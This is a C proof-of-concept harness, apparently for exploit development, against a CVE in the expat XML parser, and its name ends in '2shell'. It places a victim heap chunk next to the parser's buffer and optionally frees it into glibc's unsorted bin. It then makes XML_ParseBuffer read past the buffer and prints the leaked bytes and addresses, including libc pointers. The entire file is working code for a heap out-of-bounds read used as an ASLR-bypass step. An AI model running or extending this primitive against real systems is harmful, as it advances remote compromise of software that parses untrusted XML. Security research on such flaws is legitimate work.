/* expatparsebuf2shell: stock-glibc neighbour probe for CVE-2026-77214.
 * Real parser, real malloc, no custom memory suite.  Places one plain
 * malloc(4096) immediately after the XML buffer, optionally frees it into
 * the unsorted bin (fd/bk carry a libc pointer), then asks ParseBuffer for
 * more bytes than GetBuffer supplied.  Records what the real character-data
 * handler actually sees.  Usage: harness-glibc-ptr CAP LEN FREE_VICTIM
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <expat.h>

static unsigned char seen[131072];
static int seen_len;

static void cdata(void *userData, const XML_Char *s, int len) {
    (void)userData;
    for (int i = 0; i < len && seen_len < (int)sizeof(seen); i++)
        seen[seen_len++] = (unsigned char)s[i];
}

int main(int argc, char **argv) {
    if (argc < 4) {
        fprintf(stderr, "usage: %s CAP LEN FREE_VICTIM(0|1)\n", argv[0]);
        return 2;
    }
    int cap = atoi(argv[1]), len = atoi(argv[2]), do_free = atoi(argv[3]);
    XML_Parser p = XML_ParserCreate(NULL);
    if (!p) return 2;
    XML_SetCharacterDataHandler(p, cdata);

    char *buf = XML_GetBuffer(p, cap);
    if (!buf) return 2;
    char *victim = malloc((size_t)cap);
    if (!victim) return 2;
    long off = victim - buf;
    memset(buf, 'A', (size_t)cap);
    buf[0] = '<'; buf[1] = 'a'; buf[2] = '>';
    memset(victim, 'B', (size_t)cap);
    if (do_free) free(victim);

    enum XML_Status st = XML_ParseBuffer(p, len, 1);
    int bcount = 0, pcount = 0;
    for (int i = 0; i < seen_len; i++) {
        if (seen[i] == 'B') bcount++;
        if (seen[i] == 'P') pcount++;
    }
    fprintf(stderr,
            "buf=%p victim=%p off=%ld cap=%d len=%d free=%d "
            "status=%d error=%d cdata_len=%d B=%d P=%d tail=",
            (void *)buf, (void *)victim, off, cap, len, do_free,
            (int)st, (int)XML_GetErrorCode(p), seen_len, bcount, pcount);
    int start = seen_len > 80 ? seen_len - 80 : 0;
    for (int i = start; i < seen_len; i++) fprintf(stderr, "%02x", seen[i]);
    fprintf(stderr, "\n");
    XML_ParserFree(p);
    return 0;
}
